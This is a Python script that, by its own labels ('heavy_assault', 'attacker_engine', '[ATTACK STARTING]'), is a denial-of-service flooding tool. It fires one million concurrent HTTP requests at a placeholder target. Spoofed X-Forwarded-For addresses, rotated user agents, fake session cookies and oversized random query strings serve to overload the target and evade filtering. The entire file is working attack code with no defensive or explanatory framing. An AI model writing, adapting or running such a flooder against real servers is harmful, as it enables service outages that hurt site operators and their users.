import asyncio
import aiohttp
import random
import string
import time

TARGET_URL = "http://TARGET_IP_HERE"
CONCURRENCY_LIMIT = 500
TOTAL_REQUESTS = 1000000

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/118.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1"
]

def generate_malicious_payload(size):
    return ''.join(random.choices(string.ascii_letters + string.digits + string.punctuation, k=size))

async def heavy_assault(session, semaphore, request_id):
    async with semaphore:
        headers = {
            "User-Agent": random.choice(USER_AGENTS),
            "Accept": "*/*",
            "Accept-Language": "en-US,en;q=0.9",
            "Cookie": f"sessionid=secret-{generate_malicious_payload(10)}; user_id={random.randint(1, 10**9)}",
            "Connection": "keep-alive",
            "X-Forwarded-For": f"{random.randint(1, 255)}.{random.randint(1, 255)}.{random.randint(1, 255)}.{random.randint(1, 255)}"
        }
        
        params = {
            "search_query": generate_malicious_payload(random.randint(500, 5000)),
            "filter": random.choice(["all", "none", "strict", "heavy"]),
            "page": random.randint(1, 100000)
        }

        try:
            start_time = time.time()
            async with session.get(TARGET_URL, headers=headers, params=params, timeout=10) as response:
                latency = time.time() - start_time
                print(f"[+] Req #{request_id} | Status: {response.status} | Latency: {latency:.3f}s")
        except Exception as e:
            print(f"[!] Req #{request_id} | Failed: {type(e).__name__}")

async def attacker_engine():
    semaphore = asyncio.Semaphore(CONCURRENCY_LIMIT)
    connector = aiohttp.TCPConnector(limit=None, ttl_dns_cache=30000)
    
    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = []
        print("[*] [ATTACK STARTING]")
        print(f"[*] Target: {TARGET_URL}")
        print(f"[*] Concurrency: {CONCURRENCY_LIMIT}")
        print("-" * 50)

        for i in range(TOTAL_REQUESTS):
            tasks.append(asyncio.ensure_future(heavy_assault(session, semaphore, i)))
            
            if i % 10 == 0:
                await asyncio.sleep(random.uniform(0.001, 0.05))

        await asyncio.gather(*tasks)

if __name__ == "__main__":
    start_wall_time = time.time()
    try:
        asyncio.run(attacker_engine())
    except KeyboardInterrupt:
        print("\n[!] Attack aborted by user.")
    except Exception as e:
        print(f"\n[!] Critical Error: {e}")
    
    total_time = time.time() - start_wall_time
    print("-" * 50)
    print("[*] [ATTACK FINISHED]")
    print(f"[*] Total Time: {total_time:.2f} seconds")
    print(f"[*] Average RPS: {TOTAL_REQUESTS / total_time:.2f}")
